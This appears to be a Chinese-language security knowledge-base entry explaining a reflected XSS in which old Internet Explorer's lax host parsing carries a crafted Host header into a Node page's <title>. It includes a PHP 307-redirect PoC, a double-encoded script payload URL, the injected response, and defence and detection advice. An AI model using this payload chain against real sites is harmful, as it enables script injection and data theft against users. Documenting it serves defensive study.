---
id: web-generic-xss-host-header-ie-lax-host-parsing-redirect-title-injection
title: Host 头注入 + IE 宽松 host 解析：307 跳转到带 %2f<%2ftitle><script>...<%2fscript><!-- 的 URL，旧版 IE 把构造串带进 Host 头，Node 端把 req.headers.host 拼进 <title> 即反射 XSS
type: scenario
domain: web
path: web/generic/xss
technique: host-header-injection-ie-lax-host-parsing-xss
tags:
- xss
- host-header
- ie
- host-parsing
- nodejs
- title
- reflected-xss
- redirect
- legacy-browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:31+08:00'
  notes: 已对照原文核对：Node req.headers.host 拼 title、307 跳转 u 参数、%252f 双重编码与 IE 版本差异（9600.17843 有效、483.15063.0 失效）均与原文一致
url: /docs/web/generic/xss/web-generic-xss-host-header-ie-lax-host-parsing-redirect-title-injection/
draft: false
kb_aliases:
- Host 头注入 XSS
- IE lax host parsing
- 宽松主机解析 XSS
- Node host header XSS
- title 注入 host
- 307 跳转 host 注入
---

## 一句话结论

Node 端把 `req.headers["host"]` 原样拼进 `<title>` 时，普通浏览器不会让 Host 头带上 `<`、`>` 之类的字符；但旧版 IE 的宽松 host 解析（lax host parsing）会接受并按 `%2f` 等编码处理 URL 主机部分：攻击者页做一次 307 跳转到 `http://target%2f<%2ftitle><script>alert(document.domain)<%2fscript><!--x` 形式的 URL 时，IE 会把带 payload 的串作为 Host 头发给目标，Node 把 Host 拼进 `<title>` 后响应变成 `</title><script>alert(document.domain)</script><!--`，反射 XSS 成立（原文实测 IE11.0.9600.17843 有效，ie11.483.15063.0 失效）。

## 原理

- **回显点**：Node HTTP 服务响应 `'<html><head><title>' + req.headers["host"] + '</title></head><body>It works!</body></html>'`（`Content-Type: text/html;charset=utf-8`、`X-XSS-Protection: 0`）。
- **为什么不能直接改 Host**：正常浏览器按 URL 生成 Host 头，不会把 `<`、`>` 放进去。
- **IE 的宽松解析**：原文引用“Host header injection + lax host parsing”思路：IE 解析 URL 主机部分较宽松，接收 `%2f` 等编码序列并在构造请求（Host 头）时把 `%2f` 当 `/` 解出来——于是 URL 的 host 段能夹带 `</title><script>...</script><!--` 这类会当 HTML 解析的串。
- **构造**：攻击者页 `11.php` 只做 `header('HTTP/1.1 307 Redirect'); header('Location: '.$_GET['u']);`（307 跳转）。`u` 参数在 URL 里写 `%252f`，经 PHP `$_GET` 解码一次后变 `%2f` 进入 Location：`http://target%2f<%2ftitle><script>alert(document.domain)<%2fscript><!--.attacker.example`。IE 跟随跳转时把 `%2f` 解成 `/`：`</title>` 闭合 title，`<script>` 执行，`</script>` 之后 `<!--` 把 DOM 余部注释掉。
- **版本边界**：原文称最新 IE11（ie11.483.15063.0）已失效，本地成功的版本为 ie11.0.9600.17843。

## 触发条件

- 服务端把 Host 头（`req.headers.host`，或 `X-Forwarded-Host` 等）未编码地拼进 HTML。
- 受害者使用仍受影响的旧版 IE（原文 ie11.0.9600.17843；新版本已修复）。
- 攻击者能把构造的带 `%2f` 的 URL 通过重定向或链接交给 IE。
- 服务端不校验 Host。

## 利用步骤

1. 找 Host 回显点（`<title>`、`<base href>` 等）并确认未编码。
2. 构造 `u=http://target%252f<%252ftitle><script>alert(document.domain)<%252fscript><!--.attacker.example`。
3. 让受害者的 IE 访问 `http://attacker.example/11.php?u=<上述 u>`，收到 307。
4. IE 跟随跳转、按宽松 host 解析把 `<`/`>` 解码进 Host 头发给目标，目标响应里的 `<script>` 执行。
5. 换载荷外带。

## PoC

```php
<?php // attacker.example/11.php : 只做 307 跳转
header('HTTP/1.1 307 Redirect');
header('Location: '.$_GET['u']);
```

```text
http://attacker.example/11.php?u=http://target.example%252f<%252ftitle><script>alert(document.domain)<%252fscript><!--.attacker.example
```

Node 端被注入后的响应形如：

```html
<html><head><title>target.example/</title><script>alert(document.domain)</script><!--.attacker.example</title></head><body>It works!</body></html>
```

- `u` 经 PHP `$_GET` 解码一次为 `%2f`，Location 中的 `%2f` 再被 IE 的宽松 host 解析解成 `/`；`</title>`、`<script>`、`</script>`、`<!--` 由此进入 Host 头。
- 原文测试：IE11.0.9600.17843 成功；ie11.483.15063.0 失败。

## 变体与关联

- 变体：`X-Forwarded-Host` 等同样反映到页面的头；其它旧浏览器对 host 中 `%2f`、`\` 的宽松处理按环境测。
- 相关：`[[web-generic-xss-safari-special-char-hostname-reflection-xss]]`（Safari 允许 hostname 含特殊字符）、`[[web-generic-xss-zzcms-ask-markit-bad-record-host-uri-stored]]`（Host/URI 落库的存储型）。
- 边界：Host 头被代理/框架过滤、现代 IE/Chromium 已修、服务端做 Host 白名单时无效。

## 检测与防御

- 修复：HTML 里不要输出 Host 原文（用配置的固定站点名，或严格校验 host 在白名单内），输出做 HTML 实体编码。
- 反向代理层拒绝 Host 头含 `%`、`<`、`>` 等非法字符的请求。
- 检测：Host 头中出现 `%2f`、`<`、`>`、`title`、`script` 片段；异常 307 跳转来源。
